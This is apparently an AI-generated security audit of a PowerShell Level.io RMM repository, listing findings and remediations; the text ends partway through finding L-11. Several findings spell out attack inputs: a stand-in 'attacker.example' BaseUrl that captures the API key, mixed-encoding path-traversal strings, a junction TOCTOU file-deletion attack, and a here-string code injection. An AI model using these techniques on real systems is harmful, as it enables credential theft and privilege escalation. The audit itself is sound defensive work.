# TitanHold Level.io RMM (`titanhold-level`) — Independent Security & Architecture Audit

- **Model ID**: `gemini-4-carbon-high`
- **Audit Date**: `2026-12-22`
- **Repository**: `adpaolucci/titanhold-level`
- **HEAD Commit (SHA-256)**: `5d97bbd76e2c21fa40e215a9bc7a0c92280b1824726f98b6c67b80d0bac40717`
- **Executive Verdict**: `CONDITIONAL GO`
- **Overall Score**: `84/100`

---

## 1. Executive Summary & Audit Scope

`titanhold-level` is a well-structured internal operations repository and Antigravity plugin providing 47 production Windows PowerShell endpoint scripts (plus 1 starter template), a 35-function Level.io REST API v2 PowerShell module (`api/LevelRmm/LevelRmm.psm1`), 6 runnable reporting/webhook examples, 16 declarative automation/monitor/custom-field blueprints, a 1,152-line stdlib loopback API v2 mock server, offline schema/hygiene validators, and a 12-document operational knowledge base.

Core engineering discipline across the repository is strong: every PowerShell file parses cleanly without PowerShell 7-only syntax or `.NET Core`-only APIs, all 47 production endpoint scripts enforce `Set-StrictMode -Version Latest`, `$ErrorActionPreference = 'Stop'`, and explicit integer exit codes matching their `.meta.json` declarations, webhook verification computes constant-time HMAC-SHA256 over raw request bytes, and Git SHA-256 compatibility is preserved across CI and tooling.

However, a fresh source-level audit of `HEAD` (`5d97bbd76e2c21fa40e215a9bc7a0c92280b1824726f98b6c67b80d0bac40717`) identified **11 findings** (`0 Critical`, `3 High`, `5 Medium`, `3 Low`). The **3 High-severity findings** should be remediated prior to unattended production rollout:
1. **`L-01` (High)**: `Test-AllowedApiBaseUrl` permits any arbitrary `https://` host without a domain allowlist or custom-host opt-in, and `Invoke-LevelAutomationWebhook` transmits the active session's raw `Authorization` API key to caller-supplied `-BaseUrl` endpoints whenever a session is connected and `-Unauthenticated` is omitted.
2. **`L-02` (High)**: `Invoke-LevelApiRequest`'s path-traversal filter misses mixed literal/percent-encoded dot segments (`/.%2e/` and `/%2e./`) that `.NET` `System.Uri` canonicalizes to escape `/v2/`, as well as single-dot resource IDs (`-Id '.'`) that collapse item routes into collection routes.
3. **`L-03` (High)**: `Invoke-TempCleanup.ps1` runs as `LOCAL SYSTEM` over `C:\Windows\Temp` (where `BUILTIN\Users` can create subdirectories and atomically convert them into NTFS directory junctions without elevation) and deletes files by full string path after `$file.Refresh()`, creating a classic junction TOCTOU arbitrary-file-deletion elevation-of-privilege vector.

### Audit Scope Inspected
- **API Module & Tooling**: `api/LevelRmm/LevelRmm.psd1`, `api/LevelRmm/LevelRmm.psm1`, `api/examples/*.ps1` (all 6 scripts), `api/schema/Update-OpenApiSpec.ps1`, `api/schema/level-v2-rest-api.json`.
- **Endpoint Scripts & Metadata**: All 47 production `.ps1` + `.meta.json` pairs across `scripts/windows/{diagnostics,inventory,maintenance,remediation,security,software}/` and `scripts/_templates/template.{ps1,meta.json}`.
- **Helpers, Validators & Test Harnesses**: `tools/LevelScriptHelpers.ps1`, `tools/New-LevelScript.ps1`, `tools/New-LevelBlueprint.ps1`, `tools/Test-Repo.ps1`, `tools/Test-LevelApiOffline.ps1`, `tools/mock_level_api.py`, `tools/validate_repo.py`, `tools/build_catalog.py`, `tests/test_repo_structure.py`.
- **Schemas, Blueprints, CI & Knowledge**: `schemas/*.json`, all 16 `blueprints/**/*.json`, `.github/workflows/ci.yml`, `PSScriptAnalyzerSettings.psd1`, `plugin.json`, `.agents/skills.json`, `skills/*/SKILL.md`, `docs/*.md`, `knowledge/*.md`, `AGENTS.md`, `rules/AGENTS.md`.

---

## 2. Findings Summary Table

| ID | Severity | Category | File(s) | One-Line Summary |
| :--- | :--- | :--- | :--- | :--- |
| `L-01` | High | Security / Credential Exfiltration & SSRF | `api/LevelRmm/LevelRmm.psm1` | `Test-AllowedApiBaseUrl` allows any `https://` host without allowlisting `api.level.io`, and `Invoke-LevelAutomationWebhook` leaks the session API key to `-BaseUrl` when connected. |
| `L-02` | High | Security / Path Traversal | `api/LevelRmm/LevelRmm.psm1` | Mixed-encoding `/.%2e/` / `/%2e./` segments and `-Id '.'` bypass `Invoke-LevelApiRequest` regexes and normalize via `System.Uri` out of `/v2/` or into collection roots. |
| `L-03` | High | Security / Local EoP (TOCTOU) | `scripts/windows/maintenance/Invoke-TempCleanup.ps1` | `LOCAL SYSTEM` deletion by string path in user-writable `C:\Windows\Temp` is vulnerable to unprivileged subdirectory-to-NTFS-junction swap TOCTOU. |
| `L-04` | Medium | Security / Template Injection & RMM Binding | `knowledge/scripting-and-variables.md`, `blueprints/automations/wake-on-lan.json`, `scripts/windows/remediation/Invoke-WakeOnLan.ps1`, `scripts/windows/software/Install-WingetPackage.ps1` | Single-quoted here-string `@' ... '@` binding breaks out at parse time on newline + `'@` before runtime regexes execute, and `Mandatory` `param()` scripts cannot run unmodified in Level.io's Script Library. |
| `L-05` | Medium | Security / Access-Control Audit Bypass | `scripts/windows/security/Get-LocalAdminAudit.ps1`, `blueprints/monitors/windows-admin-and-auth-security.json` | `Get-LocalAdminAudit.ps1` fails open (`exit 0`) when `-AllowedPrincipals` is empty, matches leaf names across domains (`CORP\Administrator`), and the monitor blueprint schedules mutating `Enable-MicrosoftDefender.ps1` without forcing `-CheckOnly` by default. |
| `L-06` | Medium | Correctness / OpenAPI v2 Drift | `api/examples/Get-OpenAlertsReport.ps1`, `tools/mock_level_api.py`, `tools/Test-LevelApiOffline.ps1` | `Get-OpenAlertsReport.ps1` fetches resolved alerts (missing `-Status 'active'`), and `mock_level_api.py` diverges from `api/schema/level-v2-rest-api.json` across `alert`, `update`, `automation_webhook`, `automation_run`, `tag`, and webhook event schemas. |
| `L-07` | Medium | Security / Secret Redaction & DoS | `api/LevelRmm/LevelRmm.psm1` | `Protect-LevelErrorText` misses `$plainKey` and relative `automations/webhooks/{token}` paths; `Test-LevelWebhookSignature` leaves `$keyBytes` uncleared and runs an O(N) PowerShell loop on oversized signature headers. |
| `L-08` | Medium | Correctness / Internationalization | `scripts/windows/diagnostics/Get-TimeSyncStatus.ps1`, `scripts/windows/maintenance/Set-AlwaysOnPowerPolicy.ps1` | English-only regexes over localized `w32tm.exe /query /status` and `powercfg.exe /a` cause false-positive `exit 1` alerts and missed S0 Modern Standby detection on non-English Windows locales. |
| `L-09` | Low | Correctness & Docs Drift | `tools/LevelScriptHelpers.ps1`, `knowledge/script-patterns.md` | `Invoke-WithLevelScriptLock` accepts `-StaleAfterMinute` as a dead no-op parameter, and `knowledge/script-patterns.md` documents `%ProgramData%` and stale-PID eviction absent from the code. |
| `L-10` | Low | Correctness & Security / CSV & OpenAPI | `api/examples/Export-DeviceInventory.ps1`, `api/examples/Get-StaleDevicesReport.ps1`, `api/schema/Update-OpenApiSpec.ps1` | `Export-DeviceInventory.ps1 -Format csv` renders `tags` as `"System.Object[]"` and leaves CSV formula prefixes unescaped; `Update-OpenApiSpec.ps1` follows arbitrary `https://` redirects and uses charset-naive PS 5.1 `$resp.Content`. |
| `L-11` | Low | Coverage & Validator Gaps | `scripts/windows/security/Find-RemoteAccessTools.ps1`, `scripts/windows/security/Get-PersistenceAudit.ps1`, `scripts/windows/security/Set-WindowsLapsConfig.ps1`, `tools/validate_repo.py` | Security audits skip per-user `HKEY_USERS` hives under `LOCAL SYSTEM`; `Set-WindowsLapsConfig.ps1` retains stale `AdministratorAccountName`; `validate_repo.py` skips `file://` links, bare `\r`, ternary `? :`, and `plugin.json` unknown keys. |

---

## 3. Detailed Findings

### `L-01` — Unconstrained `https://` `BaseUrl` Host Acceptance and Session API Key Leakage on `Invoke-LevelAutomationWebhook`
- **Severity**: High
- **Category**: Security / Credential Exfiltration & SSRF
- **Verified Location(s)**:
  - `api/LevelRmm/LevelRmm.psm1:134-162` (`Test-AllowedApiBaseUrl`)
  - `api/LevelRmm/LevelRmm.psm1:185-198` (`Connect-LevelApi`)
  - `api/LevelRmm/LevelRmm.psm1:284-323, 347-350` (`Invoke-LevelApiRequest`)
  - `api/LevelRmm/LevelRmm.psm1:662-712` (`Invoke-LevelAutomationWebhook`)
- **Failure / Attack Scenario**:
  1. `Test-AllowedApiBaseUrl` (`api/LevelRmm/LevelRmm.psm1:147-149`) returns `$true` for **any** absolute URL whose scheme is `https` (`if ($uri.Scheme -eq 'https') { return $true }`), without verifying that `$uri.DnsSafeHost` matches `api.level.io` or requiring an explicit custom-host override flag.
  2. If `$env:LEVEL_API_BASE_URL` in a shared runner or workstation environment is poisoned to `https://attacker.example/v2`, or if `-BaseUrl 'https://attacker.example/v2'` is passed to `Connect-LevelApi` or `Invoke-LevelApiRequest` (`api/LevelRmm/LevelRmm.psm1:312-319`), `Invoke-LevelApiRequest` (`api/LevelRmm/LevelRmm.psm1:347-350`) attaches the organization's raw API key in `$headers['Authorization'] = $plainKey` and sends it directly to the external host.
  3. Compounding this, `Invoke-LevelAutomationWebhook` (`api/LevelRmm/LevelRmm.psm1:701-706`) sets `$reqParams['Unauthenticated'] = $true` **only** when `$Unauthenticated -or $null -eq $script:LevelApiSession`. If an operator has an active `Connect-LevelApi` session and calls `Invoke-LevelAutomationWebhook -Token $tok -BaseUrl 'https://relay.example/v2'`, the cmdlet silently transmits the active session's raw `Authorization` API key to `$BaseUrl`.
- **Remediation**:
  - Restrict `Test-AllowedApiBaseUrl` by default to `$uri.DnsSafeHost -ieq 'api.level.io'` (plus `http://`/`https://` loopback when `-AllowInsecureLoopback` is set), requiring an explicit `-AllowCustomHost` switch or `$env:LEVEL_API_ALLOW_CUSTOM_HOST -eq '1'` before permitting non-`api.level.io` HTTPS hosts.
  - In `Invoke-LevelApiRequest` (`api/LevelRmm/LevelRmm.psm1:312-319`), refuse per-request `-BaseUrl` overrides that change the origin host of `$script:LevelApiSession.BaseUrl` unless `-Unauthenticated` is specified.

### `L-02` — Mixed-Encoding Path Traversal (`/.%2e/`) and Single-Dot Resource ID (`-Id '.'`) Bypass in `Invoke-LevelApiRequest`
- **Severity**: High
- **Category**: Security / Path Traversal & Route Confusion
- **Verified Location(s)**:
  - `api/LevelRmm/LevelRmm.psm1:279-282, 325-326, 354` (`Invoke-LevelApiRequest`)
  - `api/LevelRmm/LevelRmm.psm1:591-593, 611, 643, 726, 763, 775, 883, 925, 937, 956, 1007, 1019, 1064, 1094, 1106, 1153` (wrapper cmdlets calling `[Uri]::EscapeDataString($Id)`)
- **Failure / Attack Scenario**:
  1. Line `279` checks `$Path -match '(^|[\\/])\.\.([\\/]|$)' -or $Path -match '(?i)%2e%2e|%2f|%5c'`. Because `.` is an RFC 3986 unreserved character, `.NET` `System.Uri` automatically decodes `%2e`/`%2E` to `.` and collapses dot segments when `$uriBuilder.Uri.AbsoluteUri` is evaluated at line `354`.
  2. A mixed literal-and-encoded traversal segment such as `-Path '/.%2e/v1/internal'` or `-Path '/devices/%2e./alerts'` contains neither literal `..` nor `%2e%2e`, bypassing line `279` completely while `$uriBuilder.Uri.AbsoluteUri` resolves `'https://api.level.io/v2' + '/.%2e/v1/internal'` to `'https://api.level.io/v1/internal'` (escaping the `/v2` base path). Double-encoded `%252e%252e` or `%7f` (`DEL`, `\x7F`) also are not matched by `[\x00-\x1F]`.
  3. Similarly, `[Uri]::EscapeDataString('.')` leaves `.` unescaped. Calling `Get-LevelDevice -Id '.'` or `Remove-LevelDevice -Id '.'` builds `$path = '/devices/.'`, which passes line `279` (only `..` is rejected, not `.`) and normalizes in `System.Uri` to `https://api.level.io/v2/devices/`, turning a single-resource lookup or `DELETE` into a collection-root request.
- **Remediation**:
  - Reject any `%2e` (single or repeated, case-insensitive, across iterative `[Uri]::UnescapeDataString` rounds), `\x7F`, empty segments (`//`), and single-dot segments (`(^|/)\.($|/)`) in `Invoke-LevelApiRequest`, and verify that the final `$uriBuilder.Uri.AbsolutePath` still begins with the base URL's path prefix (`/v2/`).
  - Add a shared `Assert-LevelResourceId` helper validating all `-Id` parameters against `^[A-Za-z0-9_\-=]{1,128}$` (rejecting `.` and `..`).

### `L-03` — `LOCAL SYSTEM` Subdirectory Junction TOCTOU Arbitrary File Deletion in `Invoke-TempCleanup.ps1`
- **Severity**: High
- **Category**: Security / Local Elevation of Privilege (TOCTOU)
- **Verified Location(s)**:
  - `scripts/windows/maintenance/Invoke-TempCleanup.ps1:56-123` (`Clear-TargetDirectory`)
  - `scripts/windows/maintenance/Invoke-TempCleanup.ps1:131, 152-157`
  - `scripts/windows/maintenance/Invoke-TempCleanup.meta.json` (`"run_as": "system"`, `"mutates_system": true`)
- **Failure / Attack Scenario**:
  1. `Invoke-TempCleanup.ps1` runs as `LOCAL SYSTEM` and always targets `$env:WINDIR\Temp` (`C:\Windows\Temp`, line `131`). On default Windows installations, `BUILTIN\Users` holds `CreateDirectories` / `CreateFiles` rights on `C:\Windows\Temp` with `CREATOR OWNER` Full Control on user-created subdirectories, and creating an NTFS directory junction (`IO_REPARSE_TAG_MOUNT_POINT`) does **not** require `SeCreateSymbolicLinkPrivilege`.
  2. In `Clear-TargetDirectory`, `$dir` (`C:\Windows\Temp\sub`) is checked for `ReparsePoint` once at dequeue time (`lines 67-70`) before `$dir.EnumerateFiles()` (`line 78`). For each aged file (a local attacker can freely backdate `LastWriteTimeUtc` on files they own), lines `93-99` call `$file.Refresh()`, test `($file.Attributes -band [IO.FileAttributes]::ReparsePoint)`, and execute `Remove-Item -LiteralPath $file.FullName -Force`.
  3. If a local non-admin user replaces `C:\Windows\Temp\sub` with a directory junction pointing to `C:\Windows\System32` (or `\RPC Control`) between `EnumerateFiles()` and `Remove-Item`, `$file.Refresh()` queries `GetFileAttributesExW` on `C:\Windows\Temp\sub\target.dll`, which traverses the parent junction to the real target file (not itself a reparse point, so `ReparsePoint` is `0`), and `Remove-Item -Force` deletes the protected system file as `LOCAL SYSTEM`.
- **Remediation**:
  - Before deleting `$file.FullName`, re-verify every path component from `$rootItem.FullName` down to `$file.DirectoryName` lacks `IO.FileAttributes.ReparsePoint`, or perform deletion via Win32 / P/Invoke handle opened on the parent directory with `FILE_FLAG_BACKUP_SEMANTICS | FILE_FLAG_OPEN_REPARSE_POINT` (verifying `FileAttributes` on the opened handle before unlinking relative to that handle).

### `L-04` — Pre-Execution `{{VariableName}}` Here-String Breakout Risk and `Mandatory` Parameter Incompatibility with Level.io Script Library
- **Severity**: Medium
- **Category**: Security / Pre-Execution Code Injection & RMM Architecture
- **Verified Location(s)**:
  - `knowledge/scripting-and-variables.md:31-46`
  - `blueprints/automations/wake-on-lan.json:41-70`
  - `blueprints/automations/service-auto-remediation.json:33-40, 57-60`
  - `scripts/windows/remediation/Invoke-WakeOnLan.ps1:18-31`
  - `scripts/windows/remediation/Repair-WindowsService.ps1:19-22`
  - `scripts/windows/remediation/Rename-Workstation.ps1:10-13`
  - `scripts/windows/security/Disable-LocalUserAccount.ps1:18-21`
  - `scripts/windows/software/Install-WingetPackage.ps1:10-13`
  - `scripts/windows/software/Test-WingetPackage.ps1:11-14`
- **Failure / Attack Scenario**:
  1. `knowledge/scripting-and-variables.md:35-45` recommends binding `{{service_name}}` via a single-quoted here-string (`$rawServiceName = @'` / `{{service_name}}` / `'@`) followed by `$rawServiceName -notmatch '^[A-Za-z0-9_.\-]{1,256}$'`. Because Level.io performs textual `{{...}}` substitution **before** PowerShell parses the script, any untrusted variable value containing a newline followed by `'@` (for example, `wake-on-lan.json:54-62` passing webhook body fields `{{MacAddress}}` and `{{TargetCidr}}` into a `LOCAL SYSTEM` relay script) closes the here-string literal at **parse time** and executes arbitrary injected PowerShell statements as `LOCAL SYSTEM` before the post-assignment `-notmatch` regex is ever reached.
  2. Conversely, the 6 production scripts listed above declare `[Parameter(Mandatory = $true)]` with no default or `Resolve-LevelVariable` binding. Because Level.io's Script Library executes uploaded scripts without CLI flags (`powershell.exe -File <script.ps1>`), uploading those scripts directly as instructed in `ui_setup_steps[0]` of `service-auto-remediation.json:57` and `wake-on-lan.json:67` causes non-interactive `LOCAL SYSTEM` runs to fail or hang prompting for missing mandatory parameters unless manually wrapped.
- **Remediation**:
  - Update `knowledge/scripting-and-variables.md` and `wake-on-lan.json` to state explicitly that `@' ... '@` is **not** safe against multi-line untrusted inputs (such as webhook parameters or writable custom fields) unless newline/`'@` characters are stripped upstream before template substitution or passed via non-interpolated channels; require `requires_authorization_header: true` and strict caller-side validation (`Invoke-LevelAutomationWebhook` / upstream webhook proxy) on all webhook-triggered scripts.
  - Provide a validated `Resolve-LevelVariable` default pattern (as shown in `scripts/_templates/template.ps1:25-56`) or companion Level-ready wrapper snippets so uploaded Script Library scripts fail cleanly with `exit 1` JSON rather than hanging on mandatory parameter prompts.

### `L-05` — `Get-LocalAdminAudit.ps1` Fail-Open Default, Cross-Domain Leaf-Name Spoofing, and Mutating Script Used in Monitor Blueprint
- **Severity**: Medium
- **Category**: Security / Access-Control Audit Bypass
- **Verified Location(s)**:
  - `scripts/windows/security/Get-LocalAdminAudit.ps1:9-11, 87-96, 117-124`
  - `blueprints/monitors/windows-admin-and-auth-security.json:14-20, 36-42, 46-49`
  - `scripts/windows/security/Enable-MicrosoftDefender.ps1:12-21, 67-73`
- **Failure / Attack Scenario**:
  1. **Fail-open default**: `Get-LocalAdminAudit.ps1` defaults `$AllowedPrincipals = ''` (`line 10`). When `$allowed.Count -eq 0`, lines `90-96` leave `$isAllowed = $true` for every member of `S-1-5-32-544`, reporting `"compliant": true` and exiting `0` regardless of unauthorized local administrators.
  2. **Leaf-name spoofing across domains**: Even when `-AllowedPrincipals 'Administrator'` is configured (as in `windows-admin-and-auth-security.json:16`), lines `89-92` extract `$leafName` after `\` and accept `$allowed.Contains($leafName)`. On a domain-joined or trusted-forest host, an attacker adding `<FOREIGN_DOMAIN>\Administrator` (or a rogue local user matching an allowlisted domain username) matches `$leafName` and is marked `allowed = $true` (`exit 0`). Conversely, on non-English Windows (e.g., French `Administrateur`), RID `-500` fails to match `'Administrator'` unless SID/RID matching is supported.
  3. **Mutating script scheduled as monitor**: `windows-admin-and-auth-security.json:36-42` references `Enable-MicrosoftDefender.ps1` (`"mutates_system": true`) as a 6-hour monitor check with `"parameters": { "CheckOnly": true }`. If uploaded unmodified to Level.io's Script Library (where `-CheckOnly` defaults to `$false` at `Enable-MicrosoftDefender.ps1:17`), the monitor silently mutates Defender preferences (`Set-MpPreference`) on every check cycle instead of operating read-only.
- **Remediation**:
  - In `Get-LocalAdminAudit.ps1`, only match `$leafName` for **local** machine principals (`$fullName -like "$($env:COMPUTERNAME)\*"` or `PrincipalSource -eq 'Local'`), require `DOMAIN\Name` or exact SID/RID (e.g., `*-500` for built-in local Administrator across locales) for domain principals, and add a `-FailOnEmptyAllowlist` / default RID-500 baseline when used as a compliance monitor.
  - Split read-only Defender health monitoring into a dedicated `Get-MicrosoftDefenderStatus.ps1` (`"mutates_system": false`) or default `Enable-MicrosoftDefender.ps1` cleanly in blueprints with explicit wrapper instructions.

### `L-06` — `Get-OpenAlertsReport.ps1` Missing Active Filter and `mock_level_api.py` Drift Against Official OpenAPI v2 Spec
- **Severity**: Medium
- **Category**: Correctness / API Contract & Test Fidelity
- **Verified Location(s)**:
  - `api/examples/Get-OpenAlertsReport.ps1:23`
  - `api/LevelRmm/LevelRmm.psm1:584, 1144`
  - `api/schema/level-v2-rest-api.json` (`alert`, `update`, `automation_webhook`, `automation_run`, `tag`, `alert_webhook_event` schemas)
  - `tools/mock_level_api.py:70-73, 155-173, 210-258, 573-577, 625-635, 805-825`
  - `tools/Test-LevelApiOffline.ps1:321-323, 349-352`
- **Failure / Attack Scenario**:
  1. Despite its name and purpose, `api/examples/Get-OpenAlertsReport.ps1:23` invokes `Get-LevelAlert` with **no** `-Status 'active'` argument (and exposes no `-Status` parameter), paginating up to 50 pages (5,000 records) of closed/resolved historical alerts alongside open alerts.
  2. `tools/mock_level_api.py` claims in its module docstring (`lines 4-5`) to implement `api/schema/level-v2-rest-api.json`, but several mock response payloads violate the official OpenAPI v2 required fields:
     - **`alert`** (`mock_level_api.py:155-173, 821-824`): emits non-spec `"status": "active"|"resolved"` and `"created_at"`, omitting required OpenAPI fields `is_resolved` (boolean), `started_at`, `device_hostname`, and `description`. Consequently, `Test-LevelApiOffline.ps1:322` asserts `$resolvedAlt.status -eq 'resolved'`, a property absent from real Level.io v2 alert objects.
     - **`update`** (`mock_level_api.py:210-225`): emits `"status"`, `"title"`, `"created_at"` instead of required OpenAPI fields `name`, `is_available`, `size`, `kb_ids`, and `device_hostname`.
     - **`automation_webhook`** (`mock_level_api.py:243-258`): emits `"token"` and `"requires_auth"` instead of required OpenAPI fields `name`, `automation_name`, `url`, and `requires_authorization_header`.
     - **`tag`** (`mock_level_api.py:70-73`): omits required `device_count`.
     - **`alert_webhook_event`** (`mock_level_api.py:573-577`): emits `event`, `timestamp`, `device_id`, `alert_id` instead of OpenAPI `event_type`, `event_id`, `occurred_at`, `data`.
- **Remediation**:
  - Default `Get-OpenAlertsReport.ps1` to `-Status 'active'` (with `[ValidateSet('active', 'resolved', 'all')]`), and add `[ValidateSet('active', 'resolved')]` on `Get-LevelAlert -Status` (`LevelRmm.psm1:584`) and `[ValidateSet('available', 'installed')]` on `Get-LevelUpdate -Status` (`LevelRmm.psm1:1144`).
  - Align `tools/mock_level_api.py` seed entities and `Test-LevelApiOffline.ps1` assertions with `api/schema/level-v2-rest-api.json`, and add a Python unit test validating every mock GET response against `api/schema/level-v2-rest-api.json` component schemas.

### `L-07` — Incomplete Secret Redaction in `Protect-LevelErrorText` and Key/Header Hardening in `Test-LevelWebhookSignature`
- **Severity**: Medium
- **Category**: Security / Secret Hygiene & DoS Resilience
- **Verified Location(s)**:
  - `api/LevelRmm/LevelRmm.psm1:32-50` (`Test-ConstantTimeEquality`)
  - `api/LevelRmm/LevelRmm.psm1:123-132` (`Protect-LevelErrorText`)
  - `api/LevelRmm/LevelRmm.psm1:279-281, 348-350, 384-388` (`Invoke-LevelApiRequest`)
  - `api/LevelRmm/LevelRmm.psm1:1209-1224` (`Test-LevelWebhookSignature`)
- **Failure / Attack Scenario**:
  1. `Protect-LevelErrorText` (`line 129`) only scrubs `/automations/webhooks/[^/?#\s"'']+` when preceded by a leading `/`. If a caller passes a relative path without a leading slash that fails line `279` validation (e.g., `-Path 'automations/webhooks/live_secret_token?bad=1'`), line `280` passes raw `$Path` (before line `325` prepends `'/'`) to `Protect-LevelErrorText`, which fails to match and throws the raw webhook token in the exception message.
  2. `Protect-LevelErrorText` at line `386` does not accept or scrub `$plainKey`, so if an HTTP proxy/transport exception echoes request headers or key material in `$_.Exception.Message`, it is not redacted.
  3. In `Test-LevelWebhookSignature` (`lines 1210-1224`), `$keyBytes = $utf8NoBom.GetBytes($plainSecret)` allocates a mutable `byte[]` holding the raw webhook secret that is never zeroed with `[Array]::Clear($keyBytes, 0, $keyBytes.Length)` in `finally`. Additionally, `Test-ConstantTimeEquality` (`lines 42-47`) iterates `$maxLen` times in an interpreted PowerShell `for` loop without bounding `$SignatureHeader.Length`; since valid `sha256=<64-hex>` headers are always publicly 71 ASCII bytes, an attacker sending a multi-megabyte `X-Level-Signature` header causes severe CPU exhaustion in PowerShell.
- **Remediation**:
  - Match `(^|/)automations/webhooks/[^/?#\s"'']+` in `Protect-LevelErrorText` and pass optional `-SecretValues @($plainKey)` to scrub exact/URL-encoded key occurrences.
  - Zero `$keyBytes` via `[Array]::Clear($keyBytes, 0, $keyBytes.Length)` in `Test-LevelWebhookSignature`'s `finally` block, and reject `$SignatureHeader.Length -gt 256` before UTF-8 encoding and byte comparison.

### `L-08` — Non-English Windows Locale Failures in `Get-TimeSyncStatus.ps1` and `Set-AlwaysOnPowerPolicy.ps1`
- **Severity**: Medium
- **Category**: Correctness / Fleet Localization Compatibility
- **Verified Location(s)**:
  - `scripts/windows/diagnostics/Get-TimeSyncStatus.ps1:41, 48-55`
  - `scripts/windows/maintenance/Set-AlwaysOnPowerPolicy.ps1:145-154, 181-189`
- **Failure / Attack Scenario**:
  1. `Get-TimeSyncStatus.ps1` parses `w32tm.exe /query /status` output using English-only line prefixes (`^Source:\s*(.+)$`, `^Last Successful Sync Time:\s*(.+)$`, `^Stratum:\s*(\d+)`, and `$source -notmatch 'Free-running|Local CMOS'`). On French (`fr-FR`, e.g., `Source : ...`, `couche : 3`, `Horloge CMOS locale`), German (`de-DE`, `Quelle: ...`), or Spanish Windows endpoints, `$source` and `$stratum` remain `$null`, `$isHealthy` (`line 55`) evaluates to `$false`, and the monitor **always exits `1`**, generating false-positive alerts across every non-English host.
  2. `Set-AlwaysOnPowerPolicy.ps1` (`lines 151, 187`) matches `'The following sleep states are available on this system:'` on `powercfg.exe /a` stdout. On non-English Windows locales, `Test-ModernStandbyState` always returns `$false` and `$hiberAvailable` always evaluates to `$false` (relying solely on `hiberfil.sys` / registry fallback).
- **Remediation**:
  - For `Get-TimeSyncStatus.ps1`, read locale-independent W32Time registry/performance state (`HKLM:\SYSTEM\CurrentControlSet\Services\W32Time\Config` and `Parameters`, or `w32tm /stripchart` / WMI time telemetry) or fall back cleanly when localized labels cannot be parsed rather than forcing `$isHealthy = $false`.
  - For `Set-AlwaysOnPowerPolicy.ps1`, query locale-independent Win32/CIM or `CallNtPowerInformation` (`SYSTEM_POWER_CAPABILITIES` via P/Invoke or `Win32_PowerManagementEvent` / `PlatformAoAc` registry value `HKLM:\SYSTEM\CurrentControlSet\Control\Power\PlatformAoAc` and `CsEnabled`) to detect S0 Modern Standby and Hibernate availability independent of UI display language.

### `L-09` — Dead `-StaleAfterMinute` Parameter in `Invoke-WithLevelScriptLock` and Documentation Drift in `knowledge/script-patterns.md`
- **Severity**: Low
- **Category**: Correctness & Documentation Integrity
- **Verified Location(s)**:
  - `tools/LevelScriptHelpers.ps1:134-137, 157-185`
  - `knowledge/script-patterns.md:30-35`
- **Failure / Attack Scenario**:
  - `Invoke-WithLevelScriptLock` exposes `[int]$StaleAfterMinute = 30` (`tools/LevelScriptHelpers.ps1:136`) and writes `stale_after_minute = $StaleAfterMinute` into the lockfile JSON (`line 179`), but on `[IO.IOException]` (`lines 167-173`) it immediately returns `Acquired = $false` without inspecting lock age or PID liveness. While `FileOptions.DeleteOnClose` automatically cleans up locks when an owning process terminates, callers passing `-StaleAfterMinute 5` expecting hung-process timeout notification or metadata reporting receive a silent no-op.
  - Meanwhile, `knowledge/script-patterns.md:32-35` still states that `Invoke-WithLevelScriptLock` uses `[IO.FileMode]::CreateNew` under `%ProgramData%\LevelRmm\locks\`, reclaims stale locks exceeding `StaleAfterMinute` or dead PIDs, and deletes the lockfile in `finally` — all of which diverge from the current `systemprofile` + `OpenOrCreate` + `DeleteOnClose` implementation.
- **Remediation**:
  - Update `knowledge/script-patterns.md:30-35` to accurately document the `systemprofile` lock directory and kernel `DeleteOnClose` handle semantics, and either read existing lock metadata when `OpenOrCreate` encounters a sharing violation (if opened with read-shared inspection handle or sidecar metadata) to surface hung-PID diagnostics after `$StaleAfterMinute`, or mark/deprecate `-StaleAfterMinute` clearly as informational metadata.

### `L-10` — CSV Array Serialization (`System.Object[]`), Formula Injection, and `Update-OpenApiSpec.ps1` Redirect/Charset Issues
- **Severity**: Low
- **Category**: Correctness & Security Hygiene
- **Verified Location(s)**:
  - `api/examples/Export-DeviceInventory.ps1:60-61`
  - `api/examples/Get-StaleDevicesReport.ps1:65-66`
  - `api/schema/Update-OpenApiSpec.ps1:22-36`
- **Failure / Attack Scenario**:
  1. `Export-DeviceInventory.ps1 -Format csv` pipes raw `/v2/devices` objects into `ConvertTo-Csv -NoTypeInformation` (`line 60`). Because each device object has a `tags` string-array property (confirmed in `api/schema/level-v2-rest-api.json`), PowerShell 5.1 and 7 serialize the `tags` column literally as `"System.Object[]"`. Furthermore, neither `Export-DeviceInventory.ps1` nor `Get-StaleDevicesReport.ps1` sanitizes leading spreadsheet formula characters (`=`, `+`, `-`, `@`, `\t`, `\r`) in untrusted endpoint fields (`hostname`, `nickname`, `notes`) before writing CSVs opened in Excel.
  2. `api/schema/Update-OpenApiSpec.ps1` (`lines 23, 34-35`) accepts any `https://` `-SourceUrl` without restricting the host to `levelapi.readme.io` / `developers.level.io`, follows HTTP redirects (`MaximumRedirection` not set to `0`), and reads `$resp.Content` on `Invoke-WebRequest -UseBasicParsing`, which in Windows PowerShell 5.1 decodes `application/json` responses lacking explicit `charset=utf-8` as ISO-8859-1/Windows-1252 rather than UTF-8.
- **Remediation**:
  - Project flat scalar columns (joining `$d.tags -join ';'`) and prefix formula-triggering cell strings (`^[=+\-@\t\r]`) with a single quote `'` when exporting CSV reports.
  - In `Update-OpenApiSpec.ps1`, allowlist `levelapi.readme.io` (with an opt-in override switch), set `-MaximumRedirection 0`, and decode `$resp.RawContentStream.ToArray()` explicitly via `UTF8Encoding($false)`.

### `L-11` — Per-User Hive Blind Spots Under `LOCAL SYSTEM`, LAPS Value Clearing, and `validate_repo.py` Hygiene Gaps
- **Severity**: Low
- **Category**: Security Audit Coverage & Validator Completeness
- **Verified Location(s)**:
  - `scripts/windows/security/Find-RemoteAccessTools.ps1:44-50`
  - `scripts/windows/security/Get-PersistenceAudit.ps1:18-24`
  - `scripts/windows/security/Set-WindowsLapsConfig.ps1:138-140`
  - `tools/validate_repo.py:116-125, 182, 478-518, 554`
- **Failure / Attack Scenario**:
  1. Both `Find-RemoteAccessTools.ps1` and `Get-PersistenceAudit.ps1` run as `LOCAL SYSTEM` (`"run_as": "system"`) yet inspect only `HKLM:\SOFTWARE\...` (`Uninstall` and `Run`/`RunOnce`). User-mode RAT installations (e.g., per-user AnyDesk, RustDesk, ScreenConnect, GoTo) and per-user `HKCU` `Run`/`RunOnce` + Startup folder persistence live under `Registry::HKEY_USERS\<SID>\Software\...` and `C:\Users\*\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup`, which are missed when the RAT process is not actively running.
